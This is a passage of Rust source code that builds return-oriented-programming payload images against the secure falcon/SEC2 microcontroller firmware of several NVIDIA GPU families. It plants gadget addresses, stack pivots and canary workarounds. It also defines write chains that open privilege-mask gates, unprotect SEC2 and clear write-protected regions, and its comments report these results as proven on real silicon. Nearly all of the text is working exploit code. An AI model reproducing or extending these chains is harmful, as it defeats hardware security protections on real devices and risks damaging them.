    let mut p = vec![0u8; V67_SIZE];
    let fill = GA_FILL.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(o + 4 <= V67_SIZE, "six-ga102 word {off:#x} outside the image");
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    put(0x1100, 7);
    put(0xF93C, 0x6140); // entry r3 = canary ptr
    put(0xF950, 0x1110); // entry pc -> write body
    for k in 0..5u32 {
        let base = 0xF954 + 0x18 * k;
        put(base, 0x6140); // frame k: r3
        put(base + 0x14, 0x1110); // frame k: ret -> write body
    }
    put(0xF9CC, 0x6140); // frame 6: r3
    put(0xF9E0, 0x699E); // frame 6 pc -> mpopaddret r0 -0x1344 (sp: 0xFFE4 -> pop r0 -> 0xFFE8 - 0x1344 = 0xECA4)
    put(0xE6A4, 0x0860); // [0xECA4] pivot pc -> mpopaddret r6 0x4 (sp enters at 0xECA8)
    put(0xE6A8, 0); // 0x0860 frame: r6 = 0
    put(0xE6AC, 0xFF); // 0x0860 frame: r5 = 0xFF (guarantees cmp b8 r5 r9 at 0x0da9 mismatches any live token 1..=0xfe)
    put(0xE6B0, 0); // 0x0860 frame: r4 = 0
    put(0xE6B4, 0x8E18); // 0x0860 frame: r3 = SE mutex 3 address
    put(0xE6B8, 0xECD8); // 0x0860 frame: r2 = destination DMEM ptr for 0xd03 (points directly at 0x0dea r2 slot)
    put(0xE6BC, 0); // 0x0860 frame: r1 = 0
    put(0xE6C0, 0); // 0x0860 frame: r0 = 0
    put(0xE6C8, 0x0D92); // 0x0860 frame: pc -> 0x0d52's 0xd03 read helper: reads 0x8e18 into D[0xECD8], mismatches r5=0xFF at 0x0da9, jumps to 0x0dd1 -> 0x0dea (mpopaddret r5 0x8)
    put(0xE6CC, 0); // 0x0dea frame: r5 = 0
    put(0xE6D0, 0); // 0x0dea frame: r4 = 0
    put(0xE6D4, 0x8E18); // 0x0dea frame: r3 = 0x8E18
    // 0xE6D8 / DMEM 0xECD8 is written at runtime by 0xd03 with live token T -> popped into r2!
    put(0xE6DC, 0); // 0x0dea frame: r1 = 0
    put(0xE6E0, 0); // 0x0dea frame: r0 = 0
    put(0xE6EC, 0x84C8); // [0xECEC] pc -> mov r10 r0 (=0), leaves r1..r5 intact, sp enters 0x84C8 at 0xECF0, canary at 0xECF4 stays GA_FILL, pc at 0xECF8
    put(0xE6F8, 0x0DAE); // [0xECF8] 0x84C8 pc -> 0x0dae with r10=0, r3=0x8e18, r2=T, r1=0, r4=0 (sp enters 0x0dae at 0xECFC, canary at 0xED18 stays GA_FILL)
    put(0xE71C, 0x81EE); // [0xED1C] 0x0dea pc -> HS clean exit
    put(0xF944, writes[0].1); // entry r1 = V1
    put(0xF948, writes[0].0); // entry r0 = A1
    for k in 1..6usize {
        let base = 0xF954 + 0x18 * (k as u32 - 1);
        put(base + 8, writes[k].1); // r1 = V_{k+1}
        put(base + 0xC, writes[k].0); // r0 = A_{k+1}
    }
    p
}

/// AD102 six-write chain (fill 0x19c, entry = writer tail 0x25c4 at
/// sp=0xff3c - the published 0x1e02 is a $r6-form popper in this build,
/// body = 0x257e (the fwmap mapping, instruction-level 1:1 with the
/// GA102 body), canary ptr 0x5f50, completion = the stock marker exit
/// 0x7a02 (r10 <- r0) -> 0x31b5 (mailbox publish) -> 0x771e clean
/// exit; pair with the stock marker 0x67b00001).
pub fn synth_six_ad102(writes: &[(u32, u32)]) -> Vec<u8> {
    let writes = six_pad(writes);
    let mut p = vec![0u8; V67_SIZE];
    let fill = AD_FILL.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    let mut put = |off: u32, v: u32| {
        let o = off as usize;
        assert!(o + 4 <= V67_SIZE, "six-ad102 word {off:#x} outside the image");
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    put(0x1100, 7);
    put(0xF93C, 0x5F50); // entry r3 = canary ptr
    put(0xF950, 0x257E); // entry pc -> write body
    for k in 0..5u32 {
        let base = 0xF954 + 0x18 * k;
        put(base, 0x5F50); // frame k: r3
        put(base + 0x14, 0x257E); // frame k: ret -> write body
    }
    put(0xF9CC, 0x5F50); // frame 6: r3
    put(0xF9D8, MARKER_AD102); // frame 6: r0 = completion marker
    put(0xF9E0, 0x7A02); // frame 6: ret -> marker gadget
    put(0xF9EC, 0x31B5); // marker gadget: publish I[0x1000]
    put(0xF9F0, 0x771E); // HS clean exit
    put(0xF944, writes[0].1); // entry r1 = V1
    put(0xF948, writes[0].0); // entry r0 = A1
    for k in 1..6usize {
        let base = 0xF954 + 0x18 * (k as u32 - 1);
        put(base + 8, writes[k].1); // r1 = V_{k+1}
        put(base + 0xC, writes[k].0); // r0 = A_{k+1}
    }
    p
}

/// The six-write dispatcher (`--gate six`): per-family synthesis of the
/// recipes.c direct-entry grammar.
pub fn synth_six(family: &str, writes: &[(u32, u32)]) -> Vec<u8> {
    match family {
        "tu102" => synth_six_tu102(writes),
        "tu11x" => synth_six_tu11x(writes),
        "ga102" => synth_six_ga102(writes),
        "ad102" => synth_six_ad102(writes),
        other => panic!("six-write grammar is not defined for family '{other}'"),
    }
}

/// AD102 zero-write walk-health probe (`--gate dive`, 2026-11-30). The
/// entry window matches the FIELD-PROVEN four-write shape (entry token
/// 0x33FC @sp=0xFF40, V-popper 0x21B2, A1@0xFF60), but the token's route
/// word @0xFF7C is hijacked to the unique negative-imm popper
/// `mpopaddret $r11 -0x57` @0xCD5 BEFORE any PRI write fires: the walk
/// then descends a planted ladder of 0xCD5 landings (net stride -0x23 per
/// hop, byte phase cycling through all mod-4 classes - each landing is an
/// explicit byte-level plant, the fill stays the stock 0x19C so a
/// divergent pc parks in the observable spin instead of running away),
/// terminates on a token (the final hop's r0 pop carries the stock
/// mailbox marker into it), publishes through 0x31B5 (I[0x1000]) and
/// exits through 0x771E (the stock DMEM scrub + clean exit). Readback
/// contract: the marker in SEC2 mailbox 0 with zero fuse-window triplets
/// = the overflow DMA, the ROP entry, the ladder mechanics AND the -0x57
/// stride all work on silicon; the ladder depth is the per-die
/// stack-underflow bound instrument (the CMP50 lesson: each die's
/// constraint floor must be measured, not assumed).
/// FIELD-FAILED on AD107 silicon (2026-11-30, dive40+dive457 byte-identical
/// deaths at the FIRST hop): the falcon pc fetch from DMEM masks the low 2
/// bits - the landing word at L=0xFF59 (all 1/2/3 mod-4 phases are forced
/// by the odd -0x27 stride) reads phase-shifted bytes, EXCI latched
/// 0x00acd59c ~= the [FF58] misread 0x000CD59C, and the core died in a
/// fault stop (CPUCTL=0, no HALT flag) before any PRI write. The ladder
/// cannot execute even one hop; the depth-bound instrument is primitive-
/// dead on this family, and the pivot closure gains a fifth wall (the
/// alignment wall) upstream of the four design walls. Kept for future
/// booter builds / other families whose fetch-alignment semantics may
/// differ (untested there).
#[deprecated(note = "FIELD-FAILED on AD107: the falcon pc fetch from DMEM is 4-byte aligned; odd-stride landings misread - see docs/evidence/ad107-28e0/dive-verdict-FIRSTHOP-DEAD.md")]
pub fn synth_ad102_dive(dive_hops: usize) -> Vec<u8> {
    assert!(
        dive_hops >= 2,
        "the dive needs at least two hops (the completion must clear the entry window)"
    );
    const FLOOR: u32 = 0xC100; // the TU102 CMP50 stack-underflow prior
    let first_landing: u32 = 0xFF59; // S_1=0xFF80 -> L_1 = 0xFF80-0x27
    let last_landing = first_landing - 0x23 * (dive_hops as u32 - 1);
    assert!(
        last_landing >= FLOOR,
        "dive_hops {dive_hops} lands at {last_landing:#x}, below the {FLOOR:#x} underflow prior"
    );
    let mut p = vec![0u8; V67_SIZE];
    let fill = AD_FILL.to_le_bytes();
    for w in p.chunks_exact_mut(4) {
        w.copy_from_slice(&fill);
    }
    // byte-level plant (landings cycle through all mod-4 phases)
    let mut put_word = |dmem: u32, v: u32| {
        let off = (dmem - 0x600) as usize;
        assert!(off + 4 <= V67_SIZE, "dive word {dmem:#x} outside the image");
        p[off..off + 4].copy_from_slice(&v.to_le_bytes());
    };
    // entry window (the four-write shape, write-1 never fires)
    put_word(0xFF48, AD_FILL); // V1 slot: never consumed as a value
    put_word(0xFF50, 0x21B2); // entry route: the V-popper
    put_word(0xFF60, AD_FILL); // A1 slot: never consumed as a value
    put_word(0xFF68, 0x33FC); // popper route: the token
    put_word(0xFF7C, 0xCD5); // token route: HIJACK - dive before write-1
    // the ladder: explicit landings, stock fill everywhere else
    for k in 0..dive_hops as u32 {
        put_word(first_landing - 0x23 * k, 0xCD5);
    }
    // completion: the final hop's 12-register pop resets r9 to the fill
    // word while r15 keeps its entry value - the canary pair is unequal,
    // so the form gadget 0x7A02 must run first (it reloads r15 from the
    // frame word at L_f+8 and r9 from D[0x5f50]; both are the fill
    // constant, so the check passes with no entry-state assumption).
    // Chain: hop r0 pop (L_f+0x53) -> form `mov $r10 $r0` = marker;
    // form routes straight to 0x31B5 (r11 <- r10, publish I[0x1000],
    // its canary save clobbers the form route word at L_f+0xc AFTER
    // consumption - benign) and 0x31B5's tail (pc <- its own entry-sp
    // word) lands the 0x771E clean exit. The completion spans 20 bytes
    // (L_f..L_f+0x14), under the 0x23 hop stride, so it never corrupts
    // the previous landing word; min hops = 2 keeps it clear of the
    // entry-window live words.
    put_word(last_landing, 0x7A02); // final landing: the form
    put_word(last_landing + 8, AD_FILL); // the form's canary word (the
    // landing phases are unaligned mod 4, so the phase-shifted fill
    // reads as garbage - plant the exact canary constant)
    put_word(last_landing + 0xC, 0x31B5); // form route: the publisher
    put_word(last_landing + 0x10, 0x771E); // publisher tail: clean exit
    put_word(last_landing + 0x53, MARKER_AD102); // the hop's r0 delivery
    p
}

/// All supported families (single source for CLI validation and tests).
/// The CMP50 stockflow construction, recovered from their GPL-2.0 driver
/// patch (reference/cmp50hx-unlock, 01-cmp50-stockflow.patch) and FIELD-PROVEN
/// on the TU106 bench 2026-11-30 (docs/evidence/tu106-1f07/pivot-attempts/
/// attempt5-l3-cmp50-SUCCESS.log): fill = 0xCBD (the token gadget as filler -
/// every unplaced slot decodes to benign executable code), then this table of
/// explicit words. The chain performs ~12 MMIO writes in one payload: FEAT
/// PLM open, SS0, pivot to the secondary stack at DMEM 0xC100 (pop-r0-r6
/// loads r6, then mov $sp $r6 at 0x64EC), SS1, FEAT relock, XP3G PLM0 open +
/// 3 policy writes, WPR2 HI/LO, SEC2 unprotect x2 - the pivot architecture's
/// proof payload.
pub const PIVOT_STOCKFLOW_WORDS: [(u32, u32); 159] = [
    (0x00000, 0x00020001),
    (0x00880, 0x00000344),
    (0x00884, 0x00000001),
    (0x01100, 0x0000000F),
    (0x0BB04, 0x000005FF),
    (0x0BB08, 0x0000FF3C),
    (0x0BB0C, 0x00000000),
    (0x0BB10, 0x00000000),
    (0x0BB14, 0x00000000),
    (0x0BB18, 0x00000000),
    (0x0BB1C, 0x00000000),
    (0x0BB20, 0x00000008),
    (0x0BB2C, 0x00000000),
    (0x0BB30, 0x00000000),
    (0x0BB34, 0x00000000),
    (0x0BB38, 0x0040966C),
    (0x0BB40, 0x00001F89),
    (0x0BB44, 0x00000000),
    (0x0BB48, 0x00000000),
    (0x0BB4C, 0xFFFFFF8F),
    (0x0BB54, 0x000010AA),
    (0x0BB5C, 0x00000000),
    (0x0BB60, 0x00000000),
    (0x0BB64, 0x00000000),
    (0x0BB68, 0x00409650),
    (0x0BB70, 0x00001F89),
    (0x0BB74, 0x00000000),
    (0x0BB78, 0x00000000),
    (0x0BB7C, 0xFFFFFFFF),
    (0x0BB84, 0x000010AA),
    (0x0BB8C, 0x00000000),
    (0x0BB90, 0x00000000),
    (0x0BB94, 0x00000000),
    (0x0BB98, 0x0008E1B0),
    (0x0BBA0, 0x00001F89),
    (0x0BBA4, 0x00000000),
    (0x0BBA8, 0x00000000),
    (0x0BBAC, 0x00000001),
    (0x0BBB4, 0x000010AA),
    (0x0BBBC, 0x00000000),
    (0x0BBC0, 0x00000000),
    (0x0BBC4, 0x00000000),
    (0x0BBC8, 0x0008E110),
    (0x0BBD0, 0x00001F89),
    (0x0BBD4, 0x00000000),
    (0x0BBD8, 0x00000000),
    (0x0BBDC, 0x00200000),
    (0x0BBE4, 0x000010AA),
    (0x0BBEC, 0x00000000),
    (0x0BBF0, 0x00000000),
    (0x0BBF4, 0x00000000),
    (0x0BBF8, 0x0008E12C),
    (0x0BC00, 0x00001F89),
    (0x0BC04, 0x00000000),
    (0x0BC08, 0x00000000),
    (0x0BC0C, 0x00000004),
    (0x0BC14, 0x000010AA),
    (0x0BC1C, 0x00000000),
    (0x0BC20, 0x00000000),
    (0x0BC24, 0x00000000),
    (0x0BC28, 0x0008E11C),
    (0x0BC30, 0x00001F89),
    (0x0BC34, 0x00000000),
    (0x0BC38, 0x00000000),
    (0x0BC3C, 0x00000000),
    (0x0BC44, 0x000010AA),
    (0x0BC4C, 0x00000000),
    (0x0BC50, 0x00000000),
    (0x0BC54, 0x00000000),
    (0x0BC58, 0x001FA828),
    (0x0BC60, 0x00001F89),
    (0x0BC64, 0x00000000),
    (0x0BC68, 0x00000000),
    (0x0BC6C, 0x000000FF),
    (0x0BC74, 0x000010AA),
    (0x0BC7C, 0x00000000),
    (0x0BC80, 0x00000000),
    (0x0BC84, 0x00000000),
    (0x0BC88, 0x008403C4),
    (0x0BC90, 0x00001F89),
    (0x0BC94, 0x00000000),
    (0x0BC98, 0x00000000),
    (0x0BC9C, 0x1FFFFE00),
    (0x0BCA4, 0x000010AA),
    (0x0BCAC, 0x00000000),
    (0x0BCB0, 0x00000000),
    (0x0BCB4, 0x00000000),
    (0x0BCB8, 0x001FA824),
    (0x0BCC0, 0x00001F89),
    (0x0BCC4, 0x00000000),
    (0x0BCC8, 0x00000000),
    (0x0BCCC, 0x000000FF),
    (0x0BCD4, 0x000010AA),
    (0x0BCDC, 0x00000000),
    (0x0BCE0, 0x00000000),
    (0x0BCE4, 0x00000000),
    (0x0BCE8, 0x008403C4),
    (0x0BCF0, 0x00001F89),
    (0x0BCF4, 0x00000000),
    (0x0BCF8, 0x00000000),
    (0x0BCFC, 0x00000000),
    (0x0BD04, 0x000010AA),
    (0x0BD08, 0x000005FF),
    (0x0BD0C, 0x00000000),
    (0x0BD10, 0x00000000),
    (0x0BD14, 0x00000000),
    (0x0BD18, 0x00008E18),
    (0x0BD1C, 0x000000C2),
    (0x0BD20, 0x00000000),
    (0x0BD24, 0x00000000),
    (0x0BD2C, 0x00000D27),
    (0x0BD30, 0x00000000),
    (0x0BD34, 0x00000000),
    (0x0BD38, 0x00000000),
    (0x0BD3C, 0x00000000),
    (0x0BD40, 0x00000000),
    (0x0BD44, 0x00000000),
    (0x0BD48, 0x00000000),
    (0x0BD54, 0x00000000),
    (0x0BD58, 0x00000000),
    (0x0BD5C, 0x00000000),
    (0x0BD60, 0x00000000),
    (0x0BD68, 0x00001CDD),
    (0x0BD6C, 0x00007C43),
    (0x0F910, 0x00003988),
    (0x0F940, 0x00001D62),
    (0x0F944, 0x00000000),
    (0x0F94C, 0x00000CC8),
    (0x0F950, 0x00000000),
    (0x0F954, 0x00000000),
    (0x0F958, 0x00000000),
    (0x0F95C, 0xFFFFFFFF),
    (0x0F968, 0x00000000),
    (0x0F96C, 0x00000000),
    (0x0F970, 0x00000000),
    (0x0F974, 0x00409650),
    (0x0F97C, 0x00001F89),
    (0x0F980, 0x00000000),
    (0x0F984, 0x00000000),
    (0x0F988, 0x88888888),
    (0x0F990, 0x000010AA),
    (0x0F998, 0x00007D34),
    (0x0F99C, 0x00000000),
    (0x0F9A0, 0x00000000),
    (0x0F9A4, 0x00409664),
    (0x0F9AC, 0x00001F89),
    (0x0F9B0, 0x00000000),
    (0x0F9B4, 0x00000000),
    (0x0F9B8, 0x00000000),
    (0x0F9C0, 0x000010AA),
    (0x0F9C4, 0x000005FF),
    (0x0F9C8, 0x0000C100),
    (0x0F9CC, 0x00000000),
    (0x0F9D0, 0x00000000),
    (0x0F9D4, 0x00000000),
    (0x0F9D8, 0x00000000),
    (0x0F9DC, 0x00000000),
    (0x0F9E0, 0x00000000),
    (0x0F9E8, 0x000064EC),
];

/// The CMP50 secondary-stack write slots: (value_off, addr_off) pairs - the
/// 10 field-proven positions in the golden layout (sig offsets). The user's
/// writes fill these in order; unused slots become no-op writes to the PBUS
/// software scratch (0x1480 <- 0xCBD) - a harmless software register.
pub const PIVOT_SECONDARY_SLOTS: [(u32, u32); 10] = [
    (0x00BB20, 0x00BB38), (0x00BB4C, 0x00BB68), (0x00BB7C, 0x00BB98),
    (0x00BBAC, 0x00BBC8), (0x00BBDC, 0x00BBF8), (0x00BC0C, 0x00BC28),
    (0x00BC3C, 0x00BC58), (0x00BC6C, 0x00BC88), (0x00BC9C, 0x00BCB8),
    (0x00BCCC, 0x00BCE8),
];

/// One secondary-stack walk pitch (0x30 bytes), offsets relative to the
/// unit's value slot. Every word is dual-purpose: the [+0x00/+0x04/+0x08]
/// triple also serves as the previous unit's write-frame cargo/pad/pc
/// slots - the walk reads the same words in two roles (replay-decoded
/// grammar, pivot-attempts README). [+0x10..+0x18] are the addr-frame pop
/// slots, [+0x28/+0x2C] the write-frame r2/r1 slots.
pub const PIVOT_UNIT_TEMPLATE: [(u32, u32); 12] = [
    (0x00, 0), // VALUE (patched per write)
    (0x04, 0xCBD), // value-frame pad / token-loop filler
    (0x08, 0x10AA), // write-frame pc (0x10AA writer)
    (0x0C, 0xCBD), // write-tail pc -> token loop
    (0x10, 0),
    (0x14, 0),
    (0x18, 0),
    (0x1C, 0), // ADDR (patched per write)
    (0x20, 0xCBD),
    (0x24, 0x1F89), // addr-frame pc -> form-args
    (0x28, 0), // write-frame r2 slot
    (0x2C, 0), // write-frame r1 slot
];
/// First extended pitch (V11 = V10 + 0x30); pitches continue every 0x30.
/// NOT 0xBD00: the stock layout's last pitch ends at V10+0x34, and the
/// end-of-chain block only starts at V10+0x30 - the off-by-4 phase shift
/// was the >10 splice failure mode (pc took a value word).
pub const PIVOT_PITCH_V11: u32 = 0xBCFC;
/// The stock end-of-chain block [start, end): last write-frame r0slot/pad/
/// pc (V10+0x30/+0x34/+0x38), the 0x5FF pop7 tail-pc word, the pop7 frame,
/// the 0xD27 bootstrap pc into the booter's real epilogue and the park
/// words. Moved wholesale when the chain extends past the 10 stock slots.
pub const PIVOT_END_BLOCK: (u32, u32) = (0xBCFC, 0xBD70);
/// Secondary-chain capacity: pitches V11..V_N with the moved end block
/// still clear of the primary window at 0xF910: V_N + 0x30 + 0x74 <=
/// 0xF910 => 0x30*(N-11) <= 0x3B70 => N <= 328.
pub const PIVOT_MAX_WRITES: usize = 328;

/// The CMP50 architecture with a parameterized secondary write chain: the
/// golden prologue/window verbatim (FEAT PLM open + SS0 arm fixed as the
/// unlock prefix), the user's (addr, value) writes in the 10 field-proven
/// secondary slots (unused slots = no-op PBUS scratch writes), the golden
/// cleanup tail verbatim. The WPR2 HI-clear + LO-restore-cold pair is
/// slot-native here - directly relevant to the TU11x handoff question
/// (#246/#280).
///
/// Chains beyond the 10 stock slots continue on the replay-decoded pitch
/// grid (0x30 units from V11 = 0xBCFC) with the end-of-chain block
/// relocated below the primary window; the interp chain-replay verifies
/// the splice end-to-end (write order + cleanup + park identical to the
/// golden walk). Byte-identical to the field-proven layout for <=10.
pub fn synth_pivot_writes(writes: &[(u32, u32)]) -> Vec<u8> {
    assert!(
        writes.len() <= PIVOT_MAX_WRITES,
        "cmp50 secondary capacity is {} writes (10 stock slots + extended pitches below the 0xF910 window)",
        PIVOT_MAX_WRITES
    );
    let mut p = synth_pivot();
    let noop: (u32, u32) = (0x0000_1480, 0x0000_0CBD);
    let word = |p: &mut Vec<u8>, off: u32, v: u32| {
        let o = off as usize;
        assert!(o + 4 <= V67_SIZE, "cmp50 word {off:#x} outside the image");
        p[o..o + 4].copy_from_slice(&v.to_le_bytes());
    };
    for (i, slot) in PIVOT_SECONDARY_SLOTS.iter().enumerate() {
        let (addr, value) = writes.get(i).copied().unwrap_or(noop);
        for (off, v) in [(slot.0, value), (slot.1, addr)] {
            word(&mut p, off, v);
        }
    }
    if writes.len() <= PIVOT_SECONDARY_SLOTS.len() {
        return p;
    }
    // Extend: move the end-of-chain block up first (copy_within is a
    // memmove - the range overlaps for small deltas), then lay the pitch
    // templates over the vacated span. The last pitch abuts the moved
    // block exactly (its write-frame cargo/pad/pc are the block's first
    // three words).
    let n = writes.len() as u32;
    let delta = 0x30 * (n - 10);
    let (b0, b1) = (PIVOT_END_BLOCK.0 as usize, PIVOT_END_BLOCK.1 as usize);
    p.copy_within(b0..b1, b0 + delta as usize);
    for k in 11..=n {
        let v = PIVOT_PITCH_V11 + 0x30 * (k - 11);
        let (addr, value) = writes[(k - 1) as usize];
        for (off, tv) in PIVOT_UNIT_TEMPLATE {
            let wv = match off {
                0x00 => value,
                0x1C => addr,
                _ => tv,
            };
            word(&mut p, v + off, wv);
        }
    }
    p
}

/// The field-proven 10-write no-close chain (the attempt7/8 H: payload,
/// sha256 2036fd08...): SS1 arm, WPR2 HI clear + LO restore to the stock
/// cold value, SEC2 unprotect x2, five SW_SCRATCH depth markers
/// (0xC0DE0001-5 @0x1488-0x1498) - and deliberately NO FEAT relock tail:
/// the door-open form the legacy driver stack accepted in-system on the
/// TU106 bench (attempt8; attempt7 GSP-ON was handoff-only, 2026-12-02
/// evidence-level correction - not a system-level GSP acceptance).
/// The FEAT PLM open + SS0 arm ride in the fixed window prefix.
pub const PIVOT_TENW_NOCLOSE: [(u32, u32); 10] = [
    (0x40966C, 0x0000_0008),
    (0x1FA828, 0x0000_0000),
    (0x1FA824, 0x1FFF_FE00),
    (0x8403C4, 0x0000_00FF),
    (0x8403C4, 0x0000_00FF),
    (0x001488, 0xC0DE_0001),
    (0x00148C, 0xC0DE_0002),
    (0x001490, 0xC0DE_0003),
    (0x001494, 0xC0DE_0004),
    (0x001498, 0xC0DE_0005),
];

pub fn synth_pivot_10w_noclose() -> Vec<u8> {
    synth_pivot_writes(&PIVOT_TENW_NOCLOSE)
}

/// The depth-validator chain: the field-proven no-close prefix rides slots
/// 1-10 verbatim, then `count`-10 cycle writes to ONE known-safe register
/// (default the PBUS software scratch 0x1480 - the loader's own canary
/// register, stateless and host-readback-proven) alternating through
/// `period` distinct values `base + ((j + phase) mod period)`. The final
/// readback encodes how deep the walk got: full traversal = base +
/// ((count-10-1 + phase) mod period); a mid-chain death leaves the residue
/// of the last successful write - two runs at phases 0 and period/2 give
/// the death position modulo 2*period (CRT). Values are pure cargo data
/// (the walk never executes them), so any u32 pattern is safe; the same-
/// address repeat is field-proven (the stock chain writes 0x8403c4 twice).
pub fn pivot_cycle_writes(
    count: usize,
    period: u32,
    phase: u32,
    base: u32,
    target: u32,
) -> Vec<(u32, u32)> {
    assert!((11..=PIVOT_MAX_WRITES).contains(&count), "cycle count {count} outside 11..={PIVOT_MAX_WRITES}");
    assert!(period >= 2, "cycle period must be >= 2 (distinguishable deaths)");
    assert!(
        base.checked_add(period - 1).is_some(),
        "cycle value range overflows u32"
    );
    let mut w = PIVOT_TENW_NOCLOSE.to_vec();
    for j in 0..(count - 10) {
        w.push((target, base.wrapping_add((j as u32 + phase) % period)));
    }
    w
}

/// The value the safe register must read back after a full traversal.
pub fn pivot_cycle_expected(count: usize, period: u32, phase: u32, base: u32) -> u32 {
    base.wrapping_add((count as u32 - 11 + phase) % period)
}

/// GA102 base-pivot capacity: writes[0] (the PLM flip, in-window) + up to
/// 58 secondary pitches. Interp-proven 2026-11-30 (capacity bisect): 59
/// walks fully green (grid + cleanup + park); 60 dies at write[0] — unit
/// 59's tail word (payload 0xF980) clobbers the writer-1 splice route at
/// 0xF978; 62 panics the image bound. The earlier "capacity 75" claim was
/// a unit-count miscalculation and is retracted.
pub const GA102_PIVOT_MAX_WRITES: usize = 59;

/// GA102 44-write all-AON PLM-only golden (default GA102 payload since
/// 2027-01-02; fixed 2027-01-02 after #686: the former 42-write image also
/// hardcoded Quadro/SS0/SS1 and a PBUS witness, defeating `quadro = false`).
///
/// Opens every AON-surviving PLM gate audited on GA102 (issue #169 / PR #444)
/// and nothing else. All value writes (SS0/SS1, Quadro) are performed
/// host-side behind the opened FEAT_PLM by the loader so `quadro = false` /
/// `\tx-no-quadro.txt` and `\tu10x-no-ss.txt` stay authoritative; the old
/// PBUS witness write was dropped as a non-PLM write.
///
/// Layout (44 writes, all PLM registers <- 0xffffffff):
/// - 10 core PLM gates: FEAT_PLM/FEAT_PLM_0, the four core XVE gates
///   (C/D4/ED0/D0), and XVE_B/fe4/D8/ff4;
/// - 34 AON completeness/research gates: FEAT 0x823b00..1c tail gates
///   (0x823b00 row-remap; 0x823b04 GFX_SPEED_SELECT; 0x823b08 KFUSE;
///   0x823b0c/10 GPC reshift; 0x823b18 MEMQUAL; 0x823b1c SECURITY_MONITOR;
///   0x823b14 is stock-open and omitted) with no value writes, XP3G_PHY
///   0x8e1b0..ec (16), PTRIM_SYS 8, NV_P2P 0x13affc, PTRIM_GPC 0x136ff0,
///   PMGR 0x00e5c4.
/// No SRIOV/ReBAR/ECC/row-remap value writes live here; those remain opt-in
/// host arms. The 42-write image 136f4a1d... (silicon-verified 2027-01-02
/// #660) is historical; this PLM-only chain is the new default and waits for
/// its own per-boot readback.
pub const GA102_AON_WRITES: [(u32, u32); 44] = [
    // --- core PLM gates (10) ---
    (0x0082_3804, 0xffff_ffff), // FEAT_OVR_PLM
    (0x0082_3800, 0xffff_ffff), // FEAT_PLM_0 (ECC overrides)
    (0x0008_8ff8, 0xffff_ffff), // XVE_C_PLM (XVE_RESET_CTRL / cold reset)
    (0x0008_8fec, 0xffff_ffff), // XVE_D4_PLM (SR-IOV/ARI unhide, BAR1 override)
    (0x0008_8ed0, 0xffff_ffff), // XVE_ED0_PLM (ReBAR cap CFG_DCC)
    (0x0008_8fe8, 0xffff_ffff), // XVE_D0_PLM (TotalVFs / CE4)
    (0x0008_8ab4, 0xffff_ffff), // XVE_B_PLM
    (0x0008_8fe4, 0xffff_ffff), // XVE AON PLM (unmapped consumer)
    (0x0008_8ff0, 0xffff_ffff), // XVE_D8_PLM
    (0x0008_8ff4, 0xffff_ffff), // XVE / AD1X_XVE_PLM
    // --- AON completeness / research gates (34) ---
    (0x0082_3b00, 0xffff_ffff), // FEAT SEC2-only ROW_REMAP gate (no 0x823824 value)
    (0x0082_3b04, 0xffff_ffff), // FEAT GFX_SPEED_SELECT_PLM (0x823830 override gate)
    (0x0082_3b08, 0xffff_ffff), // FEAT KFUSE_PLM
    (0x0082_3b0c, 0xffff_ffff), // FEAT RESHIFT_GPC_RAIL_PLM
    (0x0082_3b10, 0xffff_ffff), // FEAT RESHIFT_GPC_CTRL_CYA_PLM
    (0x0082_3b18, 0xffff_ffff), // FEAT MEMQUAL_PLM
    (0x0082_3b1c, 0xffff_ffff), // FEAT SECURITY_MONITOR_PLM
    (0x0008_e1b0, 0xffff_ffff), // XP3G_PHY PLM0
    (0x0008_e1b4, 0xffff_ffff), // XP3G_PHY PLM4
    (0x0008_e1b8, 0xffff_ffff), // XP3G_PHY PLM8
    (0x0008_e1bc, 0xffff_ffff), // XP3G_PHY PLMC
    (0x0008_e1c0, 0xffff_ffff),
    (0x0008_e1c4, 0xffff_ffff),
    (0x0008_e1c8, 0xffff_ffff),
    (0x0008_e1cc, 0xffff_ffff),
    (0x0008_e1d0, 0xffff_ffff),
    (0x0008_e1d4, 0xffff_ffff),
    (0x0008_e1d8, 0xffff_ffff),
    (0x0008_e1dc, 0xffff_ffff),
    (0x0008_e1e0, 0xffff_ffff),
    (0x0008_e1e4, 0xffff_ffff),
    (0x0008_e1e8, 0xffff_ffff),
    (0x0008_e1ec, 0xffff_ffff),
    (0x0013_7c94, 0xffff_ffff), // PTRIM_SYS
    (0x0013_7cd4, 0xffff_ffff),
    (0x0013_7f34, 0xffff_ffff),
    (0x0013_7f3c, 0xffff_ffff),
    (0x0013_7f58, 0xffff_ffff),
    (0x0013_7f68, 0xffff_ffff),
    (0x0013_7f7c, 0xffff_ffff),
    (0x0013_7f80, 0xffff_ffff),
    (0x0013_affc, 0xffff_ffff), // NV_P2P
    (0x0013_6ff0, 0xffff_ffff), // PTRIM_GPC (AVFS ADC)
    (0x0000_e5c4, 0xffff_ffff), // PMGR
];

/// Logical write chain of the default GA102 44-write PLM-only AON golden.
pub fn preset_ga102_aon() -> Vec<(u32, u32)> {
    GA102_AON_WRITES.to_vec()
}

/// Synthesize the default GA102 44-write PLM-only AON golden on the
/// field-proven GA102 base-pivot lane (capacity 59). Pinned in
/// assets/manifest.rs, loader/src/main.rs and tests/goldens.rs.
pub fn synth_ga102_aon() -> Vec<u8> {
    synth_ga102_pivot(&GA102_AON_WRITES)
}

/// GA102 depth validator: the PLM flip prefix (the write also unlocks the
/// card, so the instrument doubles as a real payload) + `count - 1` cycle
/// writes to the safe register riding the base-pivot secondary grid. Same
/// value grammar as the tu102 validator, base default 0xC0DE_2000 (the
/// +0x1000 offset keeps GA102 witness readbacks distinguishable from the
/// TU106 bench's 0xC0DE_1000-class residues in a shared ssdiag log).
pub fn ga102_pivot_cycle_writes(
    count: usize,
    period: u32,
    phase: u32,
    base: u32,
    target: u32,
) -> Vec<(u32, u32)> {
    assert!(
        (3..=GA102_PIVOT_MAX_WRITES).contains(&count),
        "cycle count {count} outside 3..={GA102_PIVOT_MAX_WRITES} (PLM flip + >=2 secondary pitches)"
    );
    assert!(period >= 2, "cycle period must be >= 2 (distinguishable deaths)");
    assert!(
        base.checked_add(period - 1).is_some(),
        "cycle value range overflows u32"
    );
    let mut w = vec![(0x823804, 0xffff_ffff)];
    for j in 0..(count - 1) {
        w.push((target, base.wrapping_add((j as u32 + phase) % period)));
    }
    w
}

